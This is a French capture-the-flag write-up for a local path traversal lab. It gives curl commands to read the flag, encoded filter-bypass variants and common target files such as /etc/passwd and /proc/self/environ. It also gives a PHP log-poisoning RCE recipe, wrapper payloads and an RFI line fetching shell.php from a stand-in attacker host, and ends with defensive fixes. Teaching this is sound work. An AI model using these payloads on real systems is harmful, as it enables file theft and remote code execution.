# La Bibliothèque Interdite — LFI / Path Traversal

Challenge cible : **http://localhost:5004/** (portail doc). Paramètre `?page=` lu directement sur le disque, sans validation.

## Résumé

Quand une application lit un fichier dont le nom ou le chemin vient de l'utilisateur, sans le valider, la séquence `../` ("dossier parent") lui permet de sortir du dossier prévu et de remonter n'importe où dans le système de fichiers — jusqu'à lire des fichiers de configuration, du code source, ou des secrets qui n'ont jamais été conçus pour être servis au public.

## Sous-types

### Path Traversal simple
On remonte l'arborescence avec `../` pour lire un fichier arbitraire en LECTURE seule, sur le système de la cible — exactement le cas de ce challenge.

### Local File Inclusion (LFI) proprement dit
Dans des langages comme PHP, le fichier n'est pas seulement lu mais **exécuté** (`include()`, `require()`). Si on arrive à faire écrire du code (ex: dans un log, un fichier de session) puis à l'inclure, la lecture de fichier devient exécution de code (RCE) — voir "log poisoning" ci-dessous.

### Remote File Inclusion (RFI)
Variante où la fonction d'inclusion accepte une URL distante (`?page=http://attaquant/shell.php`) plutôt qu'un chemin local : le serveur télécharge et exécute du code hébergé par l'attaquant. Nécessite une configuration permissive (`allow_url_include=On` en PHP), de plus en plus rare.

### Null byte injection (historique)
Sur de vieux systèmes (PHP < 5.3.4), ajouter `%00` après le nom de fichier tronquait la chaîne côté C sous-jacent, permettant de contourner un suffixe imposé (ex: `.php` forcé) : `page=../../etc/passwd%00`. Obsolète sur les runtimes modernes, mais bon réflexe à connaître si tu croises un vieux système.

## Comment ça marche

Le serveur fait l'équivalent de :

```python
open("/app/pages/" + page)
```

Si tu mets `../../etc/passwd` dans `page`, le chemin final remonte hors de `/app/pages/`. `..` = "dossier parent" en Unix comme en Windows.

## 1. Confirmer la vulnérabilité

```
http://localhost:5004/?page=accueil.txt      (normal)
http://localhost:5004/?page=../app.py         (sort du dossier pages)
```

```bash
curl -s "http://localhost:5004/?page=../app.py"
```

## 2. Remonter jusqu'au flag

Le flag est dans `/app/secret/flag.txt`, et `pages/` est dans `/app/pages/`. Un seul `../` suffit :

```bash
curl -s "http://localhost:5004/?page=../secret/flag.txt"
```

Si un filtre bloque `../` littéral, variantes classiques :

```
..%2f..%2fsecret/flag.txt          # URL-encodé
....//....//secret/flag.txt        # double les points (contourne un remplacement naïf de "../")
..\/..\/secret/flag.txt
%2e%2e%2f%2e%2e%2fsecret%2fflag.txt
..%252f..%252fsecret/flag.txt      # double encodage
```

## 3. Cas classiques en dehors de ce challenge (connaissances générales)

Fichiers système souvent ciblés :

```
/etc/passwd
/etc/hosts
C:\Windows\win.ini
/proc/self/environ                 # peut contenir des secrets en variables d'env
/var/log/apache2/access.log        # utile pour LFI -> RCE (log poisoning)
```

**LFI vers RCE (log poisoning)**, principe général :

```bash
# 1. injecter du code PHP dans un log via le User-Agent
curl -s "http://CIBLE/" -A "<?php system(\$_GET['c']); ?>"
# 2. inclure le log pour l'exécuter
curl -s "http://CIBLE/?page=../../../var/log/apache2/access.log&c=id"
```

(Ce challenge n'a pas d'interpréteur PHP ni de logs inclus — c'est pour la culture générale, pas applicable ici tel quel.)

## 4. Wrappers PHP utiles (si la cible est en PHP, pas ce challenge)

```
php://filter/convert.base64-encode/resource=index.php   # lire le code source en base64
php://input                                              # injecter du contenu via le corps POST
data://text/plain,<?php system('id');?>                  # si allow_url_include=On
```

## 5. Reconnaissance : robots.txt et codes HTTP

Avant même de chercher une faille, regarde toujours `robots.txt` — il liste les chemins que le
site ne veut pas voir indexés par Google, ce qui en dit souvent long sur sa structure interne :

```bash
curl -s http://localhost:5004/robots.txt
```

Sur ce challenge, il révèle l'existence d'une page "interne" (`internal-docs.txt`) ET la position
relative du dossier secret par rapport au dossier public (`../secret/`) — littéralement le chemin
de traversal à utiliser, offert en clair. En vrai, ce genre de fuite est fréquent : une entrée
`Disallow` écrite avec de bonnes intentions ("cache ça aux moteurs de recherche") révèle au
contraire son existence à quiconque regarde — `robots.txt` ne protège jamais rien, il indique juste.

Sur ce challenge précis, **le code HTTP ne t'aide pas** : l'application répond toujours `200 OK`,
qu'un fichier existe ou non — seul le texte du corps change (`Erreur: [Errno 2] No such file...`
vs le contenu réel). C'est une leçon en soi : certaines applications masquent systématiquement les
vrais codes d'erreur, et tu dois alors fuzzer en comparant le **contenu** de la réponse (ou sa
taille), pas son statut HTTP — exactement ce que fait l'option `-fr`/`-fc` de `ffuf` plus bas.

Sur une cible réelle, les codes comptent en revanche énormément :

| Code observé | Ce que ça présage | Étape suivante |
|---|---|---|
| **200** | Le fichier existe et est lisible avec le chemin donné | Continuer à remonter les dossiers (`../`) depuis ce point de départ confirmé |
| **404** | Le fichier ou le chemin n'existe pas à cet endroit précis (ou l'appli le maquille volontairement en 404) | Essayer une autre profondeur de `../`, un autre nom de fichier |
| **403** | Le fichier existe mais les permissions du process serveur ne permettent pas de le lire | Chercher un autre fichier lisible par ce compte, ou une faute de configuration de permissions (trop souvent, tout est lisible par "others") |

## 6. Outils

```bash
# ffuf pour fuzzer les niveaux de traversal et les fichiers cibles
ffuf -u "http://localhost:5004/?page=FUZZ" -w /usr/share/wordlists/traversal.txt

# LFISuite / dotdotpwn pour automatiser
dotdotpwn -m http -h localhost -p 5004 -k "root:"
```

## Défense

- Ne jamais construire un chemin fichier à partir d'une entrée utilisateur brute.
- Normaliser puis vérifier que le résultat reste **sous** le dossier autorisé — la correction du challenge serait :

```python
import os
base = os.path.realpath("/app/pages")
target = os.path.realpath(os.path.join(base, page))
if not target.startswith(base + os.sep):
    abort(400)  # tentative de sortie du dossier autorisé
```

- Préférer une liste blanche de noms de fichiers autorisés (un `dict` id → chemin fixe) plutôt qu'un filtrage de `../`, toujours contournable par un encodage oublié.
- Ne jamais faire confiance à une extension de fichier ou un filtrage de chaîne seul (`%00`, double encodage, etc. le prouvent).
